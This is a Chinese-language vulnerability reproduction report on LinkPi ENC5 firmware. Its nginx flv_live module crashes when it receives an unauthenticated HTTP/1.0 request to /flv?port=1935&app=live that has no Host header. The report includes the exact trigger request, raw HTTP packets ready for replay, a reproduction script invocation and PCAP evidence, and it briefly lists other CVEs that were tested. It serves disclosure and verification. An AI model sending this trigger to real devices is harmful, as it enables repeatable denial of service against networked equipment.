# VULN-flvlive-null-deref-dos —— LinkPi ENC5 20260930 nginx `flv_live` 未认证空指针解引用（HTTP/1.0 无 Host 头 → nginx worker SIGSEGV，80 端口 HTTP 服务崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（非 PHP / 非 Qt 面：`/usr/nginx` 自定义模块静态审计 + 80 端口暴露路径实测）
- 漏洞组件：`/usr/nginx/sbin/nginx`（nginx/1.22.1，静态 ARM32，UPX 压缩；configure 参数
  `--add-module=../nginx-http-flv-module-1.2.4 --add-module=../nginx_mod_h264_streaming-2.2.7
  --with-http_mp4_module`），漏洞函数是厂商编入的 `ngx_http_flv_live_connect_init()`
  （`ngx_http_flv_live_module.c`）。
- 暴露面：`/usr/nginx/conf/web.conf` 的 `location /flv { flv_live on; ... }`（80 端口，未认证）；
  配合 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`（flv_live 要求请求参数 `port` 命中已配置的
  rtmp 监听端口 1935）。
- 根因（源码级，nginx-http-flv-module 1.2.4 `ngx_http_flv_live_module.c`）：
  ```
  ngx_http_flv_live_connect_init(ngx_rtmp_session_t *s, ngx_str_t *app, ngx_str_t *stream)
  {
      ngx_rtmp_connect_t           v;
      ...
      ngx_memcpy(v.app, app->data, ngx_min(app->len, sizeof(v.app) - 1));
      ngx_memcpy(v.args, r->args.data, ngx_min(r->args.len, sizeof(v.args) - 1));
      ngx_memcpy(v.flashver, "flv_live 1.1", ngx_strlen("flv_live 1.1"));

      *ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL, "http://%V/%V",
              &r->headers_in.host->value, app) = 0;      /* <= r->headers_in.host 未判 NULL */
      ...
  }
  ```
  `r->headers_in.host` 被无条件解引用。nginx 核心只对 HTTP > 1.0 要求 Host 头
  （`ngx_http_process_request_header`：`if (r->headers_in.host == NULL &&
  r->http_version > NGX_HTTP_VERSION_10) → 400`），因此**一个合法的 HTTP/1.0 无 Host 请求**进入
  该函数时 `r->headers_in.host == NULL`，`&r->headers_in.host->value` 是近 NULL 指针，
  `ngx_snprintf` 按 `ngx_str_t` 读取它的 `len/data` → **SIGSEGV，nginx worker 进程崩溃**。
- 触发（经宿主发布端口 80 的 nginx，未认证）：
  ```
  GET /flv?port=1935&app=live&stream=<rand> HTTP/1.0
  X-Repro-Nonce: <nonce>
  （无 Host 头）
  ```
  调用链：`ngx_http_flv_live_handler`（location /flv 的 `flv_live on`）→
  `ngx_http_flv_live_preprocess`（校验 port=1935 命中 rtmp 监听、要求 `app` 参数）→
  `ngx_http_flv_live_init_connection` / `init_session` →
  `ngx_rtmp_fire_event(NGX_HTTP_FLV_LIVE_REQUEST)` → `ngx_http_flv_live_request` →
  `ngx_http_flv_live_connect_init` → 空指针解引用。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php`（HTTP/1.0 无 Host）→ 302 `/login.php`
    （HTTP/1.0 无 Host 是合法请求，nginx 正常受理）
  - 对照 2：`GET /dashboard.php`（HTTP/1.1 + Host）→ 302 `/login.php`
  - 对照 3：无 Host 但 `port=1936`（非 rtmp 监听端口）的 `/flv` 请求 → HTTP **500**，worker 存活
    （preprocess 直接报错返回，证明「无 Host」本身不崩，要走到 connect_init 才崩）
  - 对照 4：带 Host 的 `/flv?port=1935&app=live` → 连接被接收并**保持打开**（≥2 s 无响应字节，
    flv_live 在等流），worker 存活
  - 触发：先开一条带 Host 的 held 连接（keeper）→ 再从另一条连接发无 Host 的
    `/flv?port=1935&app=live` HTTP/1.0 → **触发连接立即被关闭且 0 字节响应**，
    **keeper 连接同时被断开**（`worker_processes 1`，同一 worker 拥有的连接随进程一起消失）
  - 恢复：触发后 `GET /dashboard.php` → 302（master 已 fork 新 worker）；再次触发同样崩溃（可重复）
  - 容器内 `/usr/nginx/logs/error.log`：
    `[alert] 22#0: worker process 1926 exited on signal 11` +
    `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - 容器内 `/tmp/log/nginx.error.log` 崩溃前最后一行：
    `flv live: *348 client connected '192.168.65.1', client: 192.168.65.1, ...
    request: "GET /flv?port=1935&app=live&stream=zz HTTP/1.0"`
    —— 容器侧来源 `192.168.65.1`（非回环，经 Docker 端口发布的客户端地址）；日志里没有
    `host:` 字段（该请求确实没有 Host 头）
- 证据：`evidence/VULN-flvlive-null-deref-dos.pcap`（见 §5）、
  `poc/VULN-flvlive-null-deref-dos.py`、本报告
- 估计严重度：CWE-476（NULL Pointer Dereference）→ 未认证远端 nginx worker 崩溃（HTTP 服务 DoS），
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**；上游同一根因已有公告
  CVE-2026-65982 / GHSA-8mc6-jrxv-29g9（nginx-http-flv-module < 1.2.14，CVSS 4.0
  `AV:N/AC:L/AT:N/PR:N/UI:N/VA:H` = **8.7 HIGH**）。
- 本固件受影响版本：nginx-http-flv-module **1.2.4**（nginx 二进制里的 configure 字符串
  `--add-module=../nginx-http-flv-module-1.2.4`），低于修复版本 1.2.14。

## 2. 前置条件与边界

- 前置条件：
  - 固件出厂 nginx 配置**原样**满足：`/usr/nginx/conf/nginx.conf` include
    `/usr/nginx/conf/rtmp.conf`（`listen 1935`）与 `/usr/nginx/conf/web.conf`
    （`location /flv { flv_live on; ... }`，`listen 80`）；`/link/shell/init/service.sh`
    里 `if [ $(jget nginx) == "true" ]; then ... /usr/nginx/sbin/nginx -p /usr/nginx`，
    `/link/config/service.json` 的 `nginx` 为 `true`。
  - 镜像 `entry.sh` 已按 `service.sh` 原样启动 nginx（80 端口），**无需任何额外容器内操作**，
    也无需启动其它 daemon；本条目未改镜像、未启动其它厂商进程。
  - 攻击者只需要能访问设备 80 端口，无需认证、无需会话、无需任何 header（恰恰是**省略** Host 头）。
- 边界（如实记录，影响定级）：
  - **nginx 的 worker 由 master 自动拉起**（实测约 1 s 内恢复）。单次请求造成的是：单个 worker
    进程崩溃 + **该 worker 上所有在飞连接被同时切断**（`worker_processes 1`，nginx.conf 第 2 行），
    攻击者持续发请求即可维持反复崩溃（每次请求必崩，确定性）；这是 DoS 而非 RCE，
    未发现内存破坏/信息泄露（崩溃点是对 `ngx_str_t` 的空指针读）。
  - 触发细节：`/flv` 请求必须带 `port=<已配置 rtmp 监听端口>`（=1935）与 `app=` 参数；
    否则 handler 先返回 500（对照 3），不会崩。
  - 同模块的另一个潜在问题（**未实测成功，未计入**）：`*ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL,
    "http://%V/%V", host, app) = 0` 在 Host+app 拼起来 ≥256 时会把终止符写到 `v.tc_url[256]`
    （结构体下一字段 1 字节 NUL 覆盖）。本轮未形成可演示影响，仅作记录。
  - 未测：真实设备（非容器）上复现（容器与设备同一 rootfs/同一二进制/同一配置）；未测
    worker_processes>1 的配置（本固件是 1）。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（本轮容器 `linkpi_enc5_20260930_bins`，宿主端口 **57356**）；
    nginx/1.22.1（静态 ARM32，qemu-arm-static 运行）、PHP/8.0.28
- 本轮改动：**无**（未在容器内启动任何 daemon、未改任何配置文件；崩溃后 master 自动拉起 worker）。
- 静态材料：
  - nginx 二进制被 UPX 压缩，字符串/指令需从运行进程内存取：`/proc/<worker>/mem` 的
    `0x18000-0x342000`（解包后 ELF 镜像）与 `0x352000-0xafb000`。
  - 上游模块源码：`winshining/nginx-http-flv-module` v1.2.4 的
    `ngx_http_flv_live_module.c`（`ngx_http_flv_live_connect_init` 中
    `*ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL, "http://%V/%V",
    &r->headers_in.host->value, app) = 0;`）。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930_bins <image>
PORT=$(docker port linkpi_enc5_20260930_bins 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-null-deref-dos \
    --capture-port "$PORT" --iface lo0 \
    --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（全部经 80 端口 nginx；每个请求都带 `X-Repro-Nonce`，全在 PCAP 中）：

| # | 请求 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php HTTP/1.0`（无 Host） | 302 `/login.php`（对照：无 Host 的 HTTP/1.0 合法） |
| 2 | `GET /dashboard.php HTTP/1.1` + Host | 302 `/login.php` |
| 3 | `GET /flv?port=1936&app=live&stream=ctl HTTP/1.0`（无 Host，端口错） | HTTP 500，worker 存活（对照） |
| 4 | `GET /flv?port=1935&app=live&stream=hold_<hex> HTTP/1.1` + Host | 连接被保持 ≥2 s 无响应，worker 存活（对照） |
| 5 | keeper：同 4 开一条 held 连接 → 另开连接发 `GET /flv?port=1935&app=live&stream=trig_<hex> HTTP/1.0`（无 Host） | 触发连接 0 字节即断；keeper 同时被断（worker 死） |
| 6 | `GET /dashboard.php HTTP/1.1` + Host | 302（master 已拉起新 worker） |
| 7 | 重复 5（新 keeper + 新触发） | 再次同样断开（可重复） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：HTTP/1.0（不带 Host）请求 `/dashboard.php` → 302（无 Host 本身不触发崩溃）

```http
GET /dashboard.php HTTP/1.0
X-Repro-Nonce: RV-85fd7104bc92594bb7d24335
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=471ba292107b6eb52e2b25152e53f3a1; path=/
Location: /login.php
```

### 第 2 步：对照：`/flv?port=1936`（未监听的 rtmp 端口）→ 500，worker 存活

```http
GET /flv?port=1936&app=live&stream=ctl HTTP/1.0
X-Repro-Nonce: RV-85fd7104bc92594bb7d24335
```

**关键响应**：

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html

<html>
<head><title>500 Internal Server Error</title></head>
<body>
<center><h1>500 Internal Server Error</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：HTTP/1.0（不带 Host）请求 `/flv?port=1935&app=live&stream=trig_<tag>` → 连接被挂起/断开（worker 段错误）

```http
GET /flv?port=1935&app=live&stream=trig_7b756cc1 HTTP/1.0
X-Repro-Nonce: RV-85fd7104bc92594bb7d24335
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：HTTP/1.0 不带 Host 是触发条件之一（PoC 的对照步说明带 Host 的 HTTP/1.1 请求不触发）；该请求没有 HTTP 响应，nginx worker 进程随即因 NULL 解引用退出，nginx master 重新拉起 worker。

### 第 4 步：验证：触发后 `GET /dashboard.php` → 仍 302（master 已重启 worker，服务恢复）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-85fd7104bc92594bb7d24335
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=898cdc648956391815845e7a4e55fe1c; path=/
Location: /login.php
```

注：PoC 在触发前打开一条 keep-alive 连接（hold），触发后该连接被断开；此处只列关键的三步。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-flvlive-null-deref-dos.pcap`
- 帧数：**84**；sha256：`fb7bae5971438cc63d7dc836d334a37b2d8b8b1d9d6b45c7de520502e4b2c9a0`
- 本次运行 nonce：`RV-85fd7104bc92594bb7d24335`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **8** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57356`（宿主发布端口）；时间窗 2026-12-20T02:14:53Z – 2026-12-20T02:14:57Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：8 个 HTTP 请求、4 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 8 (**302**)
  - 帧 17 `GET /dashboard.php` → 帧 19 (**302**)
  - 帧 29 `GET /flv?port=1936&app=live&stream=ctl` → 帧 31 (**500**)
  - 帧 41 `GET /flv?port=1935&app=live&stream=hold_7b756cc1` → （无 HTTP 响应）
  - 帧 49 `GET /flv?port=1935&app=live&stream=keep_7b756cc1` → （无 HTTP 响应）
  - 帧 57 `GET /flv?port=1935&app=live&stream=trig_7b756cc1` → （无 HTTP 响应）
  - 帧 71 `GET /dashboard.php` → 帧 73 (**302**)
  - 帧 83 `GET /flv?port=1935&app=live&stream=keep_7339f331` → （无 HTTP 响应）

### 5.2 关键响应（本次抓包）

- 帧 8（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **302**（空 body）
- 帧 31（stream 2）→ HTTP **500**，body: `<html> <head><title>500 Internal Server Error</title></head> <body> <center><h1>500 Internal Server Error</h1></center> <hr><center>nginx/1.22.1</cent…`
- 帧 73（stream 6）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS nginx-http-flv-module flv_live NULL-deref worker crash via GET /flv?port=1935&app=live HTTP/1.0 without Host; no-Host /flv trigger -> 0 bytes (eof=True); held keeper connection dropped (eof); dashboard 302 after trigger (worker respawned); repeat trigger identical (2nd keeper dropped)`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` HTTP/1.0 无 Host | 302 `/login.php`（合法请求） | 302 |
| 对照 2 | `GET /dashboard.php` HTTP/1.1 + Host | 302 `/login.php` | 302 |
| 对照 3 | `GET /flv?port=1936&app=live` HTTP/1.0 无 Host | 500，worker 存活 | 500 |
| 对照 4 | `GET /flv?port=1935&app=live` HTTP/1.1 + Host | 连接保持、无响应、worker 存活 | 保持 open |
| 触发 | keeper（带 Host）+ 无 Host 的 `/flv?port=1935&app=live` HTTP/1.0 | 触发连接 0 字节断开 + keeper 被断 | 命中 |
| 恢复 | 触发后 `GET /dashboard.php` | 302（新 worker） | 302 |
| 重复 | 再开 keeper 再触发 | 同样断开 | 命中 |

## 7. 本轮其他已测候选（未出条目，如实记录）

非 PHP / 非 Qt 的 C/C++ 面（本轮范围）：

- **nginx 版本/内置模块**：`nginx -V` 为 1.22.1 + `--with-http_mp4_module` +
  `--with-http_v2_module` + OpenSSL 1.0.2d。
  - `mp4;` 指令（`/files/`、`/usb/` 两个 location，alias 到 `/root/usb/`）实测由 **nginx 内置
    `ngx_http_mp4_module`** 处理（不带 `?start=` 时走静态文件 200 + ETag；带 `?start=1` 时进
    mp4 模块并因非 MP4 内容返回 500；响应无 `X-Mod-H264-Streaming` 头）。
    CVE-2024-7347（mp4 模块越界读，NVD CVSS 3.1 **4.7**，CVSS 4.0 5.7）与本固件 1.22.1 相符，
    但 < 7.0 且需先能把 crafted mp4 放进 `/root/usb/`（`uploadStorage.php` 未认证可上传），
    按用户 ≥7.0 门槛**未出条目**。
  - CVE-2022-41741 / CVE-2022-41742（mp4 模块内存破坏/泄露，7.8/7.1）修复于 1.22.1，
    **本固件已是修复版本**（不影响）。
  - CVE-2023-44487（HTTP/2 Rapid Reset，7.5）需 listen http2，本配置 `listen 80;` 未启用 http2。
  - `nginx_mod_h264_streaming 2.2.7` 编入但 `mp4` 指令被 `ngx_http_mp4_module` 抢占
    （模块注册顺序在前），其 `ngx_streaming_handler` 不可达（实测无 `X-Mod-H264-Streaming` 头）。
  - 其余 location（`/config/`、`/res/`、`/timezone/`、`/files/`、`/usb/`、`/snap/`、`/hls/`）：
    `..`/编码穿越被 nginx 规范化；`/config/` 未认证可读已由本轮其它条目
    `VULN-nginx-config-alias-disclosure` 交付，不重复。
  - 其它监听端口 1935（rtmp）、8888（rtmp stat/control）、8801/8802、88：镜像只 EXPOSE 80，
    `docker run -itdP` 下宿主不可达；80 端口也没有到这些端口的 proxy/跳转（`/live/` 是
    302 到 `$host:8090`，`/flv` 是进程内 RTMP 会话而不是 TCP 转发）。**未计 PASS**。
- **非 Qt 二进制**：
  - `/link/bin/sls`（SRT live server，`sls.conf` 监听 8080，未发布端口、无 nginx 反代）、
    `/link/bin/rtc`（只是 RTC 时钟工具 `/dev/hi_rtc`，非 `/webrtc` 后端）、
    `/link/bin/onvif/onvif_srvd` + `wsdd`（ONVIF，未发布端口）、
    `/link/bin/avahi-daemon`、`/link/bin/dbus-daemon`、`/usr/bin/rtty`、`/usr/bin/ngrokc`、
    `/link/bin/frpc`（出向客户端/未启动）。**80 端口 nginx 无到它们的路由**，无法按契约
    「未受信来源经宿主发布端口 80 实测」，未出条目。
  - `/usr/local/sbin/sshd`（OpenSSH）：`service.json` 中 `ssh:true`，但容器未启动 sshd，
    22 端口未发布，无法按契约实测。
- 说明：本条目是「非 PHP、非 Qt」面唯一的 ≥7.0 可实测项（另两个方向：nginx 其它端口不可达、
  其它二进制不在 80 端口路径上）。

## 8. 参考

- 固件 `/usr/nginx/conf/web.conf`（`location /flv { flv_live on; ... }`、`location /files/` 的 `mp4;`）、
  `/usr/nginx/conf/rtmp.conf`（`listen 1935`）、`/usr/nginx/conf/nginx.conf`
  （`worker_processes 1;`、`include /usr/nginx/conf/rtmp.conf;`）
- `/usr/nginx/sbin/nginx`（解包内存镜像里的 configure 字符串
  `--add-module=../nginx-http-flv-module-1.2.4 --add-module=../nginx_mod_h264_streaming-2.2.7
  --with-http_mp4_module`，模块符号 `ngx_http_flv_live_module` / `ngx_http_flv_live_join` /
  `ngx_http_flv_live_send_header` / `ngx_http_flv_live_append_shared_bufs` /
  `ngx_http_flv_live_set_status`）
- 上游模块源码：`winshining/nginx-http-flv-module` v1.2.4 `ngx_http_flv_live_module.c`
  — `ngx_http_flv_live_preprocess()`（port/app 校验）、`ngx_http_flv_live_request()`、
  `ngx_http_flv_live_connect_init()`（`*ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL,
  "http://%V/%V", &r->headers_in.host->value, app) = 0;`）
- 上游公告（外部数据，仅引用）：CVE-2026-65982 / GHSA-8mc6-jrxv-29g9
  （nginx-http-flv-module < 1.2.14，CVSS 4.0 8.7），描述与本轮实测根因一致
- 本报告 §3（镜像/固件环境）、`REPORT-VULN-jsonrpc-null-deref-dos.md`
  （同轮另一处空指针 DoS，CVSS 7.5 的定级参照）
